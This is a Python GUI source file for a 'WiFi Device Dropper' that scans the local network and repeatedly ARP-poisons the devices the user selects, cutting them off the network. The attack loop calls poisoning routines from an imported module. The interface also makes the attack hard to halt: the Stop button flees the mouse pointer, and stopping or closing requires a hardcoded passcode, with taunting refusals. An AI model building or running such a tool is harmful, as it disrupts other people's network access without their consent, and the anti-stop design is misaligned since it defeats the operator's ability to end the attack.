#!/usr/bin/env python3
"""Native cross-platform GUI for the WiFi device dropper (authorized testing only).
Uses only the Python standard library (tkinter/ttk) plus the local modules, so it
runs natively on Windows, macOS and Linux with no extra installs."""
import sys
import time
import random
import socket
import threading
import tkinter as tk
from tkinter import ttk, messagebox, simpledialog

import ps_kicker as core
from device_labels import classify_device, _has_real_vendor

STOP_PASSCODE = "165222"


def default_gateway() -> str:
    try:
        from scapy.all import conf
        gw = conf.route.route("0.0.0.0")[2]
        return "" if gw in ("0.0.0.0", None) else gw
    except Exception:
        return ""


def local_cidr() -> str:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ".".join(ip.split(".")[:3]) + ".0/24"
    except Exception:
        return "192.168.1.0/24"


class DropperGUI:
    def __init__(self, root):
        self.root = root
        self.stop_event = threading.Event()
        self._dropping = False
        self.hosts = []
        root.title("WiFi Device Dropper")
        root.minsize(760, 480)
        self._build()
        root.protocol("WM_DELETE_WINDOW", self.on_close)

    def _build(self):
        self.root.columnconfigure(0, weight=1)
        self.root.rowconfigure(1, weight=1)

        top = ttk.Frame(self.root, padding=(10, 10, 10, 4))
        top.grid(row=0, column=0, columnspan=2, sticky="ew")
        top.columnconfigure(5, weight=1)

        ttk.Label(top, text="Network (CIDR)").grid(row=0, column=0, sticky="w")
        self.cidr_var = tk.StringVar(value=local_cidr())
        ttk.Entry(top, textvariable=self.cidr_var, width=20).grid(row=0, column=1, padx=(6, 16))

        ttk.Label(top, text="Gateway IP").grid(row=0, column=2, sticky="w")
        self.gw_var = tk.StringVar(value=default_gateway())
        ttk.Entry(top, textvariable=self.gw_var, width=16).grid(row=0, column=3, padx=6)

        self.scan_btn = ttk.Button(top, text="Scan", command=self.on_scan)
        self.scan_btn.grid(row=0, column=4, padx=6)

        ttk.Label(top, text="Tip: Ctrl/Shift-click to select multiple devices",
                  foreground="#888888").grid(row=1, column=0, columnspan=6, sticky="w", pady=(6, 0))

        table = ttk.Frame(self.root, padding=(10, 0))
        table.grid(row=1, column=0, columnspan=2, sticky="nsew")
        table.columnconfigure(0, weight=1)
        table.rowconfigure(0, weight=1)

        cols = ("ip", "type", "host", "mac", "vendor")
        widths = (120, 170, 150, 140, 180)
        self.tree = ttk.Treeview(table, columns=cols, show="headings", selectmode="extended")
        for c, w in zip(cols, widths):
            self.tree.heading(c, text=c.upper())
            self.tree.column(c, width=w, anchor="w", stretch=(c in ("type", "host", "vendor")))
        self.tree.grid(row=0, column=0, sticky="nsew")
        self.tree.tag_configure("gw", foreground="#888888")
        vsb = ttk.Scrollbar(table, orient="vertical", command=self.tree.yview)
        self.tree.configure(yscrollcommand=vsb.set)
        vsb.grid(row=0, column=1, sticky="ns")

        bottom = ttk.Frame(self.root, padding=(10, 8))
        bottom.grid(row=2, column=0, columnspan=2, sticky="ew")
        bottom.columnconfigure(2, weight=1)
        self.selall_btn = ttk.Button(bottom, text="Select All", command=self.on_select_all, state="disabled")
        self.selall_btn.grid(row=0, column=0)
        self.drop_btn = ttk.Button(bottom, text="Drop Selected", command=self.on_drop, state="disabled")
        self.drop_btn.grid(row=0, column=1, padx=6)

        self.status = tk.StringVar(value="Ready.")
        ttk.Label(bottom, textvariable=self.status).grid(row=0, column=2, sticky="e", padx=(6, 0))

        self.stop_btn = tk.Button(self.root, text="Stop", command=self.on_stop,
                                  fg="#c0392b", activeforeground="#c0392b",
                                  font=("Segoe UI", 12, "bold"), padx=12, pady=5,
                                  relief="raised", bd=2)
        self.stop_btn.bind("<Enter>", self._dodge)
        self.root.bind_all("<Motion>", self._maybe_flee)
        self.root.bind("<Control-p>", lambda e: self.on_stop())
        self.root.bind("<Control-P>", lambda e: self.on_stop())
        self._pulse_size = 12
        self._pulse_dir = 1
        self._pulse()

        logframe = ttk.Frame(self.root, padding=(10, 0, 10, 10))
        logframe.grid(row=3, column=0, columnspan=2, sticky="ew")
        logframe.columnconfigure(0, weight=1)
        self.log = tk.Text(logframe, height=7, wrap="word", relief="flat",
                           background="#f4f4f4", highlightthickness=1,
                           highlightbackground="#cccccc")
        self.log.grid(row=0, column=0, sticky="ew")
        self.log.configure(state="disabled")

    def _log(self, msg):
        def append():
            self.log.configure(state="normal")
            self.log.insert("end", msg + "\n")
            self.log.see("end")
            self.log.configure(state="disabled")
        self.root.after(0, append)

    def _set_status(self, s):
        self.root.after(0, lambda: self.status.set(s))

    def on_scan(self):
        cidr = self.cidr_var.get().strip()
        try:
            core.validate_cidr(cidr)
        except ValueError as e:
            messagebox.showerror("Invalid network", str(e))
            return
        self.scan_btn.configure(state="disabled")
        self.drop_btn.configure(state="disabled")
        self.selall_btn.configure(state="disabled")
        self._set_status("Scanning ...")
        self._log(f"Scanning {cidr} ...")
        threading.Thread(target=self._scan_worker, args=(cidr,), daemon=True).start()

    def _scan_worker(self, cidr):
        try:
            hosts = core.scan_network(cidr)
        except Exception as e:
            self._log(f"Scan error: {e}"); self._set_status("Scan failed")
            self.root.after(0, lambda: self.scan_btn.configure(state="normal")); return
        if sys.platform.startswith("linux") and not core.arp_privileges_available():
            self._log("Scan used ping + neighbor table (no root). "
                      "To drop devices, run: sudo -E python3 gui.py")
        for h in hosts:
            h["vendor"] = core.lookup_vendor(h["mac"])
        core.resolve_hostnames(hosts)
        for h in hosts:
            h["type"] = classify_device(h["mac"], h["vendor"], h.get("host", ""))
        hosts.sort(key=lambda x: tuple(int(o) for o in x["ip"].split(".")))
        self.hosts = hosts
        self.root.after(0, lambda: self._populate(hosts))

    def _populate(self, hosts):
        self.tree.delete(*self.tree.get_children())
        gw = self.gw_var.get().strip()
        for h in hosts:
            is_gw = h["ip"] == gw
            vendor = h["vendor"] if _has_real_vendor(h["vendor"]) else ""
            dtype = "Router/AP (gateway)" if is_gw else h["type"]
            iid = self.tree.insert("", "end", values=(h["ip"], dtype, h.get("host", ""), h["mac"], vendor))
            if is_gw:
                self.tree.item(iid, tags=("gw",))
        self.scan_btn.configure(state="normal")
        self.drop_btn.configure(state="normal")
        self.selall_btn.configure(state="normal")
        self._set_status(f"{len(hosts)} device(s) found.")
        self._log(f"{len(hosts)} device(s) found.")

    def on_drop(self):
        sel = self.tree.selection()
        if not sel:
            messagebox.showinfo("No selection", "Select one or more devices to drop.")
            return
        gw_ip = self.gw_var.get().strip()
        try:
            core.validate_ip(gw_ip)
        except ValueError as e:
            messagebox.showerror("Invalid gateway", str(e)); return
        targets = []
        for iid in sel:
            ip, dtype, host, mac, vendor = self.tree.item(iid, "values")
            if ip == gw_ip:
                messagebox.showwarning("Gateway skipped", "You can't drop the gateway itself.")
                continue
            targets.append({"ip": ip, "mac": mac})
        if not targets:
            return
        if sys.platform.startswith("linux") and not core.arp_privileges_available():
            messagebox.showerror(
                "Root required",
                core.linux_privilege_hint(),
            )
            return
        names = "\n".join(f"   {t['ip']}   {t['mac']}" for t in targets)
        if not messagebox.askyesno("Confirm", f"Drop these {len(targets)} device(s)?\n\n{names}"):
            return
        self.stop_event.clear()
        self._dropping = True
        self.stop_btn.place(relx=0.5, rely=0.55, anchor="center")
        self.stop_btn.lift()
        self.drop_btn.configure(state="disabled")
        self.selall_btn.configure(state="disabled")
        self.scan_btn.configure(state="disabled")
        self._set_status("Resolving gateway ...")
        threading.Thread(target=self._drop_worker, args=(targets, gw_ip), daemon=True).start()

    def _drop_worker(self, targets, gw_ip):
        try:
            gw_mac = core.resolve_mac(gw_ip)
        except SystemExit as e:
            self._log(str(e)); self._finish_drop(); return
        except Exception as e:
            self._log(f"Error: {e}"); self._finish_drop(); return
        if not gw_mac:
            self._log("Cannot resolve gateway MAC — check the gateway IP.")
            self._set_status("Gateway unreachable"); self._finish_drop(); return

        self._log(f"Gateway {gw_ip} ({gw_mac}) — dropping {len(targets)} device(s).")
        self._set_status(f"Dropping {len(targets)} device(s) ...")
        rounds = 0
        send_error = None
        try:
            while not self.stop_event.is_set():
                for t in targets:
                    try:
                        core._poison(t["ip"], t["mac"], gw_ip, gw_mac)
                    except Exception as e:
                        if send_error is None:
                            send_error = str(e)
                            self._log(f"Drop send failed: {e}")
                rounds += 1
                if rounds % 15 == 0:
                    self._log(f"{rounds} poison rounds sent, still dropping")
                time.sleep(core.POISON_INTERVAL)
        finally:
            for t in targets:
                try:
                    core._restore(t["ip"], t["mac"], gw_ip, gw_mac)
                except Exception:
                    pass
            self._log("Stopped. ARP tables restored.")
            self._finish_drop()

    def on_select_all(self):
        items = [i for i in self.tree.get_children() if "gw" not in self.tree.item(i, "tags")]
        self.tree.selection_set(items)

    def _pulse(self):
        self._pulse_size += self._pulse_dir
        if self._pulse_size >= 26:
            self._pulse_dir = -1
        elif self._pulse_size <= 11:
            self._pulse_dir = 1
        self.stop_btn.configure(font=("Segoe UI", self._pulse_size, "bold"))
        if self._dropping and not self.stop_btn.winfo_ismapped():
            self.stop_btn.place(relx=0.5, rely=0.55, anchor="center")
            self.stop_btn.lift()
        self.root.after(80, self._pulse)

    def _dodge(self, _event=None):
        root = self.root
        rw, rh = root.winfo_width(), root.winfo_height()
        bw = self.stop_btn.winfo_width() or 100
        bh = self.stop_btn.winfo_height() or 30
        mx, my = bw // 2 + 6, bh // 2 + 6
        px = root.winfo_pointerx() - root.winfo_rootx()
        py = root.winfo_pointery() - root.winfo_rooty()
        best = None
        for _ in range(10):
            cx = random.randint(mx, max(mx, rw - mx))
            cy = random.randint(my, max(my, rh - my))
            d = (cx - px) ** 2 + (cy - py) ** 2
            if best is None or d > best[0]:
                best = (d, cx, cy)
        self.stop_btn.place(x=best[1], y=best[2], anchor="center")
        self.stop_btn.lift()

    def _maybe_flee(self, event):
        if not self._dropping:
            return
        bx, by = self.stop_btn.winfo_rootx(), self.stop_btn.winfo_rooty()
        bw, bh = self.stop_btn.winfo_width(), self.stop_btn.winfo_height()
        cxc, cyc = bx + bw / 2, by + bh / 2
        if abs(event.x_root - cxc) < bw / 2 + 75 and abs(event.y_root - cyc) < bh / 2 + 75:
            self._dodge()

    def on_stop(self):
        if not self._dropping:
            return
        code = simpledialog.askstring("Locked", "Enter passcode to stop the drop:",
                                      show="*", parent=self.root)
        if code is None:
            return
        if code != STOP_PASSCODE:
            messagebox.showwarning("Wrong passcode", "Nope — it keeps running 😏")
            return
        self.stop_event.set()
        self._set_status("Stopping ...")

    def _finish_drop(self):
        def done():
            self._dropping = False
            self.stop_btn.place_forget()
            self.drop_btn.configure(state="normal")
            self.selall_btn.configure(state="normal")
            self.scan_btn.configure(state="normal")
            self.status.set("Ready.")
        self.root.after(0, done)

    def on_close(self):
        if self._dropping:
            code = simpledialog.askstring("Locked", "Enter passcode to close:",
                                          show="*", parent=self.root)
            if code != STOP_PASSCODE:
                if code is not None:
                    messagebox.showwarning("Locked", "Wrong passcode — window stays open 😏")
                return
        self.stop_event.set()
        self.root.after(1400, self.root.destroy)


def _apply_native_theme(root):
    try:
        style = ttk.Style()
        names = style.theme_names()
        if sys.platform.startswith("win") and "vista" in names:
            style.theme_use("vista")
        elif sys.platform == "darwin" and "aqua" in names:
            style.theme_use("aqua")
        elif "clam" in names:
            style.theme_use("clam")
        style.configure("Treeview", rowheight=24)
    except Exception:
        pass


def main():
    root = tk.Tk()
    _apply_native_theme(root)
    DropperGUI(root)
    root.mainloop()


if __name__ == "__main__":
    main()
